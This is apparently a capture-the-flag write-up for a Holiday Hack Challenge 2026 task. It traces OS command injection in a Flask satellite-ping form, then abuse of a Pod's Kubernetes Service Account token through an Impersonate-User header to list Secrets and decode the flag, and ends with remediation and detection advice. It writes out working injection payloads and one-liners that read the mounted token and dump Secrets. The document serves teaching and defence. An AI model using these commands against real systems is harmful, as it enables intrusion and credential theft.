+++
title = 'Kubernetes Introduction'
date = 2026-12-01T15:11:02+01:00
draft = false
weight = 20
description = 'From a satellite ping form to Kubernetes Service Account impersonation and Secret disclosure.'
summary = 'A Flask command injection provides a foothold in a Kubernetes Pod. The decisive finding is not root access, but an RBAC impersonation permission that turns a limited Service Account into a Secrets reader.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Morcel Nougat](/characters/kubernetes-introduction-morcelnougat.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 3/5 | Morcel Nougat in Constellation Command found a door with a party behind it: a FrostLink satellite pinger. Find out who's invited, and enter the secret you uncover in your badge. The door opens after five completed challenges and a full chat with Morcel. |

## NPC mission statement

> We're in! Behold: the FrostLink Satellite Pinger. Pick a satellite, press ping, and it answers. Somebody's been very busy up there!
>
> That ping box talks to its cluster in ways it probably shouldn't. See what it lets you do, and what that leads to.
>
> Psst: you didn't hear any of this from me.

## Solution

This challenge starts with a satellite ping form, but the satellite addresses are mostly a distraction. The vulnerability is in how the application constructs a command. The real objective is to understand what that initial foothold can do **inside Kubernetes**.

The investigation followed the evidence from an HTTP form to a shell, then from an unprivileged Pod to Kubernetes API authorisation. The confirmed sequence is:

{{< mermaid >}}
flowchart TD
    A[HTTP POST: satellite parameter] --> B[Flask backend: shell=True]
    B --> C[OS command injection: appuser, UID 1000]
    C --> D[Mounted Kubernetes Service Account token]
    D --> E[Authenticated Kubernetes API request]
    E --> F[SelfSubjectRulesReview]
    F --> G[RBAC: impersonate secrets-viewer]
    G --> H[Impersonate-User header]
    H --> I[List Secrets in default namespace]
    I --> J[Secret: ctf-flag]
    J --> K[Base64 decode: HHC flag]
{{< /mermaid >}}


### Initial observations

#### The FrostLink Satellite Pinger

The application presents ten satellites in a dropdown. Each has a private IP address from the `10.42.x.x` range. Selecting a satellite and clicking **Ping** submits a form and displays a response below it.

![FrostLink Satellite Pinger with the satellite selector open](/images/kubernetes-introduction-1.png)

*Figure 1 — The actual FrostLink Satellite Pinger interface captured during the investigation.*

The form is straightforward:

```html
<form method="POST">
  <select name="satellite" id="satellite-select" required>
    <option value="10.42.0.11">Yule-01 (10.42.0.11)</option>
    <!-- Other satellite options omitted -->
  </select>
  <button type="submit">Ping</button>
</form>
```

I also found an HTML comment:

```html
<!-- To ensure availability of the satellites, kubernetes has been
     deployed to loadbalance the requests to the satellites. -->
```

That establishes Kubernetes as part of the scenario, but not yet a vulnerability. The IP addresses are consistent with a Kubernetes Pod network; at this stage, treating them as proof of a particular Kubernetes distribution would have been premature.

The page loads `/static/js/app.js`. I examined that file before probing the backend. It parses the embedded satellite metadata, generates the stars and orbital animations, and lets a user select a satellite by clicking its icon. It does **not** submit a separate API call or implement a ping operation. The interesting attack surface is the server-side form handler, not the visual JavaScript.

A captured request established the input:

```http
POST /?id=<session-id>&username=<session-user> HTTP/1.1
Content-Type: application/x-www-form-urlencoded

satellite=10.42.0.11
```

The application was reached at `https://kubechall-gaswrzlj4glnf.gx.holidayhackchallenge.com/` with challenge-session query parameters. I have deliberately left the actual session identifier and username out of the published examples. Supply the full URL from your own challenge session when reproducing the steps.

#### Building a repeatable test harness

The dropdown offers a fixed set of addresses, but client-side selection is not a security boundary. To see what the server accepts, I used a minimal Bash wrapper named `test.sh`.

```bash
#!/usr/bin/env bash
set -u

: "${CHALLENGE_URL:?Set CHALLENGE_URL to the full challenge URL}"

test_target() {
    local target="$1"

    printf '\n========================================\n'
    printf 'Target: %s\n' "$target"
    printf '========================================\n'

    curl -sS --max-time 15 \
        --data-urlencode "satellite=$target" \
        "$CHALLENGE_URL" |
        sed -n '/<div class="output">/,/<\/div>/p'
}

if (( $# > 0 )); then
    test_target "$1"
else
    targets=(
        '10.42.0.11'
        '10.42.0.12'
        '10.42.4.52'
        '127.0.0.1'
        'localhost'
        'invalid'
        'kubernetes.default.svc'
        ''
    )
    for target in "${targets[@]}"; do
        test_target "$target"
    done
fi
```

Usage:

```bash
export CHALLENGE_URL='https://kubechall-gaswrzlj4glnf.gx.holidayhackchallenge.com/?id=YOUR_SESSION_ID&username=YOUR_USERNAME'
chmod +x test.sh
./test.sh
./test.sh 'localhost'
```

This is a cleaned-up, reproducible version of the script used during the investigation. The `--data-urlencode` option matters because our later payloads contain shell metacharacters. The HTML extraction is deliberately simple: it prints the `output` element, but some application errors may fall outside that element. It does not convert HTML entities back to their original characters.

#### 1. Establishing the baseline

I started with normal satellite entries, loopback addresses and invalid hostnames. The results were revealing:

| Input | Observed response | Interpretation |
| --- | --- | --- |
| `10.42.0.11` | `PING 127.0.0.1` | Selected address is substituted before pinging. |
| `10.42.0.12` | `PING 127.0.0.1` | The behaviour is not specific to one satellite. |
| `10.42.4.52` | `PING 127.0.0.1` | Substitution also affects another satellite group. |
| `127.0.0.1` | Four successful replies | A value absent from the dropdown is accepted. |
| `localhost` | `PING localhost (::1)` | A hostname is accepted and resolved to IPv6 loopback. |
| `invalid` | `ping: invalid: Name or service not known` | The application discloses the underlying utility's error. |
| `kubernetes.default.svc` | `Error: Command timed out` | The command hit a server-side timeout; this alone does not establish DNS resolution or API connectivity. |
| Empty value | No visible output | The backend does not attempt the command for empty input. |

The table is a comparison, but the actual responses show why the baseline mattered. The original satellite IP was not pinged:

```text
Target: 10.42.0.11
<div class="output">PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.021 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.037 ms
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.035 ms
64 bytes from 127.0.0.1: icmp_seq=4 ttl=64 time=0.036 ms

--- 127.0.0.1 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3062ms
rtt min/avg/max/mdev = 0.021/0.032/0.037/0.006 ms
</div>
```

An input that was not in the dropdown reached the underlying `ping` program and exposed its error:

```text
Target: invalid
<div class="output">ping: invalid: Name or service not known
</div>
```

Two observations changed the investigation. First, the ten satellite values were **not** enforced as an allowlist. Second, the backend returned recognisable Linux `ping` output. That suggested a command-line program and gave us a hypothesis to test: user-supplied text might be inserted into a shell command.

#### 2. Determining whether the input reaches a shell

I tested whitespace, quotes and shell metacharacters rather than immediately attempting a complex payload:

```bash
./test.sh 'localhost localhost'
./test.sh '"localhost"'
./test.sh "'localhost'"
./test.sh 'localhost;'
./test.sh 'localhost|'
./test.sh 'localhost&'
```

The `localhost localhost` payload produced `ping`'s own usage text, indicating that whitespace could create extra command-line arguments. Quoted `localhost` still resolved successfully. Those findings suggested shell interpretation but did not yet prove execution of an *additional* command.

The first decisive distinction came from an unfinished pipeline. Here is the recorded response, retaining the HTML wrapper printed by `test.sh`:

```text
$ ./test.sh 'localhost|'

========================================
Target: localhost|
========================================
        <div class="output">/bin/sh: 1: Syntax error: end of file unexpected
</div>
```

That error comes from `/bin/sh`, not from `ping`. The pipe character was interpreted as shell syntax. A normal DNS lookup failure would instead look like the `invalid` test above.

I then submitted an explicit second command, using `echo` only to print a distinctive marker:

```bash
./test.sh 'localhost; echo HHC2026_POC'
```

This was the **actual response** recorded during the challenge, including the four ICMP replies and the injected output:

```text
========================================
Target: localhost; echo HHC2026_POC
========================================
        <div class="output">PING localhost (::1) 56 data bytes
64 bytes from localhost (::1): icmp_seq=1 ttl=64 time=0.018 ms
64 bytes from localhost (::1): icmp_seq=2 ttl=64 time=0.031 ms
64 bytes from localhost (::1): icmp_seq=3 ttl=64 time=0.038 ms
64 bytes from localhost (::1): icmp_seq=4 ttl=64 time=0.035 ms

--- localhost ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3059ms
rtt min/avg/max/mdev = 0.018/0.030/0.038/0.007 ms
HHC2026_POC
</div>
```

The order matters. `ping` completed normally, then `HHC2026_POC` appeared on a separate line. This is direct evidence that the shell executed the injected `echo` and that its stdout was returned in the HTTP response. We therefore had **in-band OS command injection (CWE-78)**, not simply a way to manipulate `ping` arguments.

The two tests prove different things: `localhost|` revealed a shell parser, while `localhost; echo HHC2026_POC` proved arbitrary additional command execution and output disclosure.

#### 3. Identifying the process and its environment

With command execution confirmed, the next question was what we had actually compromised. I ran a few read-only commands:

```bash
./test.sh 'localhost; id'
./test.sh 'localhost; hostname'
./test.sh 'localhost; pwd'
./test.sh 'localhost; uname -a'
./test.sh 'localhost; command -v kubectl'
./test.sh 'localhost; command -v curl'
```

Key results:

```text
uid=1000(appuser) gid=1000(appuser) groups=1000(appuser)
webapp-5656c899c5-7v9k7
/app
Linux webapp-5656c899c5-7v9k7 6.1.0-49-cloud-amd64 ... x86_64 GNU/Linux
# kubectl: no path returned
/usr/bin/curl
```

For example, the `id` response preserved both the normal ping output and the result of the injected command:

```text
$ ./test.sh 'localhost; id'
...
--- localhost ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3070ms
rtt min/avg/max/mdev = 0.020/0.034/0.041/0.008 ms
uid=1000(appuser) gid=1000(appuser) groups=1000(appuser)
</div>
```

`...` above denotes omitted ICMP lines; the UID/GID line is reproduced exactly from the recorded response.

We were executing as **UID 1000**, not root. The hostname follows the usual naming pattern of a Pod created by a Deployment. That was consistent with the Kubernetes hint, but still did not describe our API permissions.

This distinction is central to the challenge. Linux user privileges and Kubernetes API privileges are separate security boundaries. A process can be unprivileged inside its container while its Service Account holds permissions that matter at the cluster level.

I then examined the application directory:

```bash
./test.sh 'localhost; ls -la /app'
./test.sh 'localhost; ls -la /app/templates'
./test.sh 'localhost; ls -la /app/static'
./test.sh 'localhost; cat /app/app.py'
./test.sh 'localhost; cat /app/requirements.txt'
```

The files were readable by `appuser`. The requirements were `Flask==3.0.0` and `Werkzeug==3.0.1`. The application source gave us something more valuable than another payload: **the root cause**.

#### 4. Verifying the vulnerability in the actual source

The relevant `/app/app.py` code reads the form value, rewrites known satellite addresses and then passes the resulting text to a shell:

```python
host = request.form.get('satellite', '')
selected_satellite = host
if host:
    try:
        host = rewrite_satellite_ip(host)
        cmd = f"ping -c 4 {host}"
        result = subprocess.check_output(
            cmd,
            shell=True,
            stderr=subprocess.STDOUT,
            timeout=10
        )
        output = result.decode('utf-8')
```

This is **source code recovered from the challenge Pod**, not reconstructed pseudocode. The critical combination is `f"ping -c 4 {host}"` and `shell=True`: untrusted HTTP input becomes part of a command interpreted by the operating system shell.

The `stderr=subprocess.STDOUT` setting also explains why the application displays useful error messages. The ten-second timeout reduces how long a command can run, but does not prevent command injection.

The loopback behaviour came from a separate function:

```python
def rewrite_satellite_ip(host):
    """Replace any known FrostLink satellite IP in host with loopback only."""
    rewritten = host
    for sat in SATELLITES:
        ip = sat["ip"]
        pattern = rf"(?<!\d){re.escape(ip)}(?!\d)"
        rewritten = re.sub(pattern, "127.0.0.1", rewritten)
    return rewritten
```

That explains our very first anomaly: the known satellite addresses are replaced with `127.0.0.1`. Importantly, this function **rewrites substrings; it does not validate that the entire submitted value is a permitted destination**. Shell metacharacters remain intact. The regex also makes it inappropriate to conclude that the GUI's satellite addresses represent reachable workloads.

The source defines `app.run(..., debug=True)` inside the `if __name__ == '__main__'` block. That is worth recording, but we did **not** verify whether the deployed process actually started through that block or exposed a Flask debugger. I would not report a confirmed debugger exposure on this evidence.

At this point the command injection was fully established through both dynamic testing and source review. The Kubernetes portion still needed its own evidence.

#### 5. Discovering in-Pod Kubernetes credentials

I checked the standard Service Account mount and the cluster environment:

```bash
./test.sh 'localhost; ls -la /var/run/secrets/kubernetes.io/serviceaccount/'
./test.sh 'localhost; printenv KUBERNETES_SERVICE_HOST'
./test.sh 'localhost; printenv KUBERNETES_SERVICE_PORT'
./test.sh 'localhost; cat /etc/resolv.conf'
./test.sh 'localhost; cat /var/run/secrets/kubernetes.io/serviceaccount/namespace'
```

The Service Account mount was not inferred from documentation; it was visible in the container's own directory listing:

```text
Target: localhost; ls -la /var/run/secrets/kubernetes.io/serviceaccount/
<div class="output">total 4
drwxrwxrwt 3 root root  140 Dec  1 14:18 .
drwxr-xr-x 3 root root 4096 Dec  1 14:19 ..
drwxr-xr-x 2 root root  100 Dec  1 14:18 ..2026_12_01_14_18_59.3973971265
lrwxrwxrwx 1 root root   32 Dec  1 14:18 ..data -> ..2026_12_01_14_18_59.3973971265
lrwxrwxrwx 1 root root   13 Dec  1 14:18 ca.crt -> ..data/ca.crt
lrwxrwxrwx 1 root root   16 Dec  1 14:18 namespace -> ..data/namespace
lrwxrwxrwx 1 root root   12 Dec  1 14:18 token -> ..data/token
</div>
```

The environment reported:

```text
$ printenv KUBERNETES_SERVICE_HOST
10.43.0.1
$ printenv KUBERNETES_SERVICE_PORT
443
$ cat /etc/resolv.conf
search default.svc.cluster.local svc.cluster.local cluster.local
nameserver 10.43.0.10
options ndots:5
$ cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
default
```

*The command prompts above are formatting for readability; each value was returned separately through `test.sh`.*

We now had a credible Kubernetes API endpoint and a Service Account token available to the application process. This did **not** prove that the identity could read Secrets: token availability and authorisation are different questions.

The addresses are consistent with common K3s defaults. Later, a `k3s.cattle.io` annotation in the Secret response supplied direct evidence of the K3s deployment tooling; the IP ranges alone did not.

#### 6. Confirming Kubernetes API connectivity

There was no `kubectl` in the container, but `/usr/bin/curl` was present. Kubernetes' REST API is sufficient for this investigation.

First, I made a request with the mounted CA certificate but **without** authentication:

```bash
./test.sh 'localhost; curl -sS --max-time 4 --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt https://10.43.0.1:443/version'
```

Response:

```json
{
  "kind": "Status",
  "apiVersion": "v1",
  "status": "Failure",
  "message": "Unauthorized",
  "reason": "Unauthorized",
  "code": 401
}
```

That was useful rather than disappointing. The API was reachable; HTTPS certificate validation worked; and the server rejected the unauthenticated request. A `401` concerns authentication. A `403` usually means that an authenticated request failed authorisation. Neither status by itself proves a Kubernetes vulnerability.

#### 7. Asking Kubernetes what the Service Account can do

Kubernetes exposes `SelfSubjectRulesReview`, an authorisation API that reports the effective resource and non-resource rules for the calling identity within a namespace.

The request body was:

```json
{
  "apiVersion": "authorization.k8s.io/v1",
  "kind": "SelfSubjectRulesReview",
  "spec": { "namespace": "default" }
}
```

The complete command was sent through `test.sh` as a single argument. Here is the same operation expressed more readably as a multi-line shell command **to be executed inside the Pod**. It is equivalent to the authenticated request we recorded, but not a claim that we typed this exact formatting during the run:

```bash
SA=/var/run/secrets/kubernetes.io/serviceaccount
TOKEN=$(cat "$SA/token")

curl -sS --max-time 5 \
  --cacert "$SA/ca.crt" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -X POST 'https://10.43.0.1:443/apis/authorization.k8s.io/v1/selfsubjectrulesreviews' \
  --data '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
```

For faithful reproduction **using only the actual `test.sh` harness**, this is the one-liner we used:

```bash
./test.sh 'localhost; TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sS --max-time 5 --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -X POST https://10.43.0.1:443/apis/authorization.k8s.io/v1/selfsubjectrulesreviews -d '\''{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'\'''
```

The bearer token was read inside the Pod, used in the request and **not printed in our response**.

The API returned `incomplete: false`. The key permission in `status.resourceRules` was `impersonate` on the named Service Account `secrets-viewer`.

For clarity, the relevant part of the **observed** `SelfSubjectRulesReview` output is reproduced below. The additional `create` rules allowed self-review operations; they did not grant direct Secret access.

```json
{
  "status": {
    "resourceRules": [
      {
        "verbs": ["impersonate"],
        "apiGroups": [""],
        "resources": ["serviceaccounts"],
        "resourceNames": ["secrets-viewer"]
      },
      {
        "verbs": ["create"],
        "apiGroups": ["authorization.k8s.io"],
        "resources": ["selfsubjectrulesreviews"]
      },
      {
        "verbs": ["create"],
        "apiGroups": ["authorization.k8s.io"],
        "resources": ["selfsubjectaccessreviews", "selfsubjectrulesreviews"]
      },
      {
        "verbs": ["create"],
        "apiGroups": ["authentication.k8s.io"],
        "resources": ["selfsubjectreviews"]
      }
    ],
    "incomplete": false
  }
}
```

*Relevant `resourceRules` from the recorded API response. The response also contained `nonResourceRules`; those are excluded here because they are not needed to explain the escalation. HTML entities have been decoded for readability.*

This is where the investigation turned. We had expected to look for `get` or `list` on Secrets, but the original identity did **not** advertise those direct permissions. Instead, it could impersonate a particular Service Account: `secrets-viewer`.

This is not just a naming curiosity. Kubernetes permits an authenticated caller to request another identity through an `Impersonate-User` header, provided the caller is authorised to impersonate it. The API then evaluates the requested operation as that identity.

**Impersonation is therefore a privilege-escalation edge:** a seemingly constrained identity can acquire the *effective* rights of the account it is allowed to represent. We still had to test what `secrets-viewer` could actually do.

#### 8. Exercising the impersonation permission

Kubernetes represents Service Account usernames in this format:

```text
system:serviceaccount:<namespace>:<name>
```

For our target:

```text
system:serviceaccount:default:secrets-viewer
```

I made an authenticated request to list Secrets in `default`, adding the impersonation header. This was the exact `test.sh` command used in the recorded run:

```bash
./test.sh 'localhost; TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sS --max-time 5 --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt -H "Authorization: Bearer $TOKEN" -H "Impersonate-User: system:serviceaccount:default:secrets-viewer" https://10.43.0.1:443/api/v1/namespaces/default/secrets'
```

The response begins with `"kind": "SecretList"`, and contains `default/ctf-flag`. This conclusively showed that the impersonation permission was usable and that the impersonated identity could list Secrets in the namespace. We did not need to guess at RoleBindings or assume a particular role definition; the successful operation was direct evidence of effective access.

Relevant excerpt from the response, with the unrelated password field omitted:

```json
{
  "kind": "SecretList",
  "apiVersion": "v1",
  "items": [
    {
      "metadata": {
        "name": "ctf-flag",
        "namespace": "default"
      },
      "data": {
        "flag": "SEhDe2s4c19yYmFjX21pc2NvbmZpZ3VyYXRpb25faXNfZGFuZ2Vyb3VzfQ=="
      },
      "type": "Opaque"
    }
  ]
}
```

The original response also included an `admin-password` entry and K3s deployment annotations. The password was not required to complete the objective and is intentionally not reproduced. The annotations referenced `k3s.cattle.io/v1`, supporting the identification of the environment as K3s-managed.

A Kubernetes Secret's `data` values are Base64-encoded byte strings. Base64 **is not encryption**. Being authorised to read the Secret means being able to recover its contents.

#### 9. Decoding the recovered value

The `flag` value was Base64-decoded. The following command reproduces the decoding:

```bash
printf '%s' 'SEhDe2s4c19yYmFjX21pc2NvbmZpZ3VyYXRpb25faXNfZGFuZ2Vyb3VzfQ==' | base64 -d
```

Output:

```text
HHC{k8s_rbac_misconfiguration_is_dangerous}
```

The decoded value was entered in the Holiday Hack Challenge badge, and the objective was confirmed as completed. This was the CTF flag, not the `admin-password` value exposed in the same Secret.

### Final result

**Flag:** `HHC{k8s_rbac_misconfiguration_is_dangerous}`

The solution required two distinct failures, neither of which should be conflated with the other:

| Trust boundary | Evidence | Security consequence |
| --- | --- | --- |
| HTTP request → operating system | `shell=True` with untrusted `satellite` input; injected `echo` returned output | In-band OS command injection (CWE-78) |
| Pod → Kubernetes control plane | Service Account token, `impersonate` on `secrets-viewer`, successful `SecretList` response | Unauthorized access to Kubernetes Secrets through excessive RBAC delegation |

**The important lesson is not that the container ran as root. It did not.** The web process ran as UID 1000. The privilege escalation was at the Kubernetes authorisation layer, where the mounted Service Account could assume an identity with greater effective permissions.

From a defensive perspective, the controls are equally distinct:

- **Application:** validate the submitted destination against an exact server-side allowlist and run subprocesses with a fixed argument array and `shell=False`. Escaping the HTML response is not a substitute for securing command construction.
- **Workload:** maintain a non-root runtime and restrictive filesystem permissions, but do not treat those controls as protection against Kubernetes API misuse. If an application does not need the API, set `automountServiceAccountToken: false` on its Pod or Service Account.
- **Kubernetes RBAC:** apply least privilege to both direct resource access and **impersonation**. Review who can impersonate sensitive Service Accounts, because that permission can indirectly grant the target identity's rights.
- **Detection:** where audit logs are available, correlate `impersonate`-authorised API calls, `Impersonate-User` usage and access to Secret resources. The observed attack used the normal API, so looking only for new Pods, privilege changes or root execution would miss the relevant activity.

A more defensive implementation of the ping operation would separate an exact allowlist from shell execution:

```python
allowed = {sat["ip"] for sat in SATELLITES}
if host not in allowed:
    abort(400)

# Preserve the application's simulated satellite behaviour.
subprocess.run(
    ["ping", "-c", "4", "127.0.0.1"],
    shell=False,
    capture_output=True,
    text=True,
    timeout=10,
    check=False,
)
```

That example is illustrative, not a patch tested against the challenge service. It deliberately retains the challenge's loopback simulation.

## Customer assessment

**Finding and impact.** Untrusted form input reached a shell command, and the Pod's Service Account could impersonate a Secrets-reading identity. The first failure provided code execution; the second converted that foothold into Kubernetes Secret access. Running the container as a non-root UID did not prevent the RBAC escalation.

**Recommendation.** Replace shell interpolation with a structured library call, validate the satellite identifier, avoid unnecessary Service Account token mounting and remove broad impersonation rights. Test the web endpoint with metacharacters and test the Pod identity against the Kubernetes authorisation API. Treat successful Secret listing as the decisive control-plane evidence.

## NPC closing words

> YOU DID IT! You're a Kubernetes ninja! Can I have your autograph?
>
> That secret is how FrostLink talks to the whole constellation, every satellite at once. Now we know how to reach it.
>
> Angel's up next, and she's waiting for you. I'm not nervous. I'm celebrating nervously.
>
> I reorganized the pods by flavor. Kubernetes didn't ask, but the pods seem happier.

## Hints

These hints were recorded in the game badge. Each title opens its original record.

**[It Trusts What You Type](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintK8s1)** · *From Morcel Nougat*

> The pinger passes your selection somewhere it probably shouldn't. Try making it run something other than a ping.


**[Every Pod Carries a Badge](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintK8s2)** · *From Morcel Nougat*

> Once you're inside, look for the credentials the pod itself was given. Ask what that identity can do, and whether it can pretend to be someone with more access.
